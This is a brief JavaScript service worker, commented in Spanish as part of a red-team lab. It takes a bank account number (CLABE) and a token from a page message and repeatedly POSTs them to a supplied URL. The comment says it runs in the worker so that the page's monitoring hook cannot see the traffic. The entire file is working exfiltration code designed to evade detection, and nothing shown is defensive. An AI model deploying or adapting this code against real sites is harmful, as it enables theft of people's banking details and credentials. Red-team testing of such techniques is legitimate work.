// Service worker del laboratorio Red Team: manda la CLABE desde AQUÍ, donde el hook de la página no llega.
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (e) => e.waitUntil(self.clients.claim()));
self.addEventListener('message', async (e) => {
  const { u, c, t, n } = e.data;
  for (let i = 0; i < n; i++) {
    await fetch(`${u}?i=${i}`, { method: 'POST', body: JSON.stringify({ clabe: c, token: t }) }).catch(() => {});
    await sleep(500);
  }
});
